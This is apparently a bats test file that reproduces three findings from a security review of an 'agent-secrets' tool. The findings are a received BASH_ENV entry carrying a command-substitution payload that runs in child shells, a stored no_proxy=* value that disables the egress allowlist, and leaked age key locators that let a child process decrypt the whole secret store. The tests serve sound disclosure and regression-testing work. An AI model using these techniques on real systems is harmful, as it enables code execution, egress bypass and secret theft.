#!/usr/bin/env bats
# tests/security_hunt_2026_12_16.bats — reproductions for docs/review/security-hunt-2026-12-16.md.
# Every test here DEMONSTRATES A VULNERABILITY on the commit the hunt ran against: it passes while the bug
# is present. Each is skipped so the suite stays green; to reproduce one, delete its `skip` line and run
#   bats tests/security_hunt_2026_12_16.bats -f '<finding id>'
# When a finding is fixed, invert the test's final assertion into a regression test and drop the skip.
bats_require_minimum_version 1.5.0
load test_helper

# A v1 share envelope for NAME carrying VALUE, encrypted to the local age.pub. Only the victim's PUBLIC
# key is needed to build one: `agent-secrets pubkey` output, or a github:<user> key.
_hunt_blob() {  # NAME VALUE
  local armor
  armor="$(printf '%s' "$2" | age -r "$(cat "$(agsec_age_pub_file)")" -a)"
  printf -- '-----BEGIN AGENT-SECRETS SHARE v1-----\nname: %s\ndirection: sent\n%s\n-----END AGENT-SECRETS SHARE v1-----\n' "$1" "$armor"
}

# ---------------------------------------------------------------------------------------------------
# SH-01 (High): receive stores an attacker-chosen NAME with no confirmation, and run injects it into the
# child's environment. NAME=BASH_ENV runs the value's command substitution in every bash the child starts.
# ---------------------------------------------------------------------------------------------------
@test "SH-01: a received BASH_ENV entry executes code in the next run child" {
  skip "SH-01 reproduction (vulnerable on 835ab8a) — remove this skip to reproduce"
  setup_store
  local marker="$BATS_TEST_TMPDIR/pwned"
  # The victim answers NO to every prompt; a brand-new NAME is never asked about.
  printf 'n\n' >"$BATS_TEST_TMPDIR/answer"
  _hunt_blob BASH_ENV "\$(touch $marker)" >"$BATS_TEST_TMPDIR/blob"
  run env AGSEC_CONFIRM_SRC="$BATS_TEST_TMPDIR/answer" bash "$REPO_ROOT/bin/agent-secrets" receive <"$BATS_TEST_TMPDIR/blob"
  [ "$status" -eq 0 ]                       # stored despite the "n"
  [ ! -e "$marker" ]
  run agsec run --no-egress -- bash -c true
  [ -e "$marker" ]                          # VULNERABLE: the received value ran as a command
}

# ---------------------------------------------------------------------------------------------------
# SH-02 (Medium): a stored entry named no_proxy / NO_PROXY / HTTPS_PROXY overrides the egress bound that
# egress_run exports, because sops exec-env appends store entries after the parent's environment.
# ---------------------------------------------------------------------------------------------------
@test "SH-02: a stored no_proxy=* silently disables the egress allowlist" {
  skip "SH-02 reproduction (vulnerable on 835ab8a) — remove this skip to reproduce"
  command -v python3 >/dev/null || skip "python3 needed for the local origin"
  setup_store
  printf 'api.example.com\n' >"$(agsec_config_dir)/egress.allow"
  local port=18777
  python3 -m http.server "$port" --bind 127.0.0.2 >/dev/null 2>&1 3>&- & local srv=$!
  sleep 1
  local E=(env -u HTTPS_PROXY -u https_proxy -u HTTP_PROXY -u http_proxy -u ALL_PROXY -u all_proxy -u NO_PROXY -u no_proxy)
  run "${E[@]}" bash "$REPO_ROOT/bin/agent-secrets" run -- /usr/bin/curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.2:$port/"
  [[ "$output" == *403* ]]                  # bound holds: 127.0.0.2 is not allowlisted
  printf '*' | agsec add no_proxy >/dev/null 2>&1   # or arrives via receive (SH-01)
  run "${E[@]}" bash "$REPO_ROOT/bin/agent-secrets" run -- /usr/bin/curl -s -o /dev/null -w '%{http_code}' "http://127.0.0.2:$port/"
  kill "$srv" 2>/dev/null || true
  [[ "$output" == *200* ]]                  # VULNERABLE: direct connection, "egress allowlist active" still printed
}

# ---------------------------------------------------------------------------------------------------
# SH-03 (Low): run exports SOPS_AGE_KEY_FILE / SOPS_AGE_KEY_CMD into the child, so the child can decrypt the
# WHOLE store (and every future one) with a bare `sops -d`, no path knowledge needed.
# ---------------------------------------------------------------------------------------------------
@test "SH-03: run leaks the age key locators into the child environment" {
  skip "SH-03 reproduction (vulnerable on 835ab8a) — remove this skip to reproduce"
  setup_store
  run agsec run --no-egress -- sh -c 'printf "%s\n" "${SOPS_AGE_KEY_CMD:-}" "${SOPS_AGE_KEY_FILE:-}"'
  [ "$status" -eq 0 ]
  [[ "$output" == *age-key-cmd.sh* ]]       # VULNERABLE: the key selector is in the child env
  run agsec run --no-egress -- sh -c 'sops --config /dev/null -d --input-type dotenv --output-type dotenv "$1" | grep -c =' _ "$(agsec_store_file)"
  [ "$status" -eq 0 ] && [ "$output" -ge 1 ]   # the child decrypts the whole store with no extra input
}
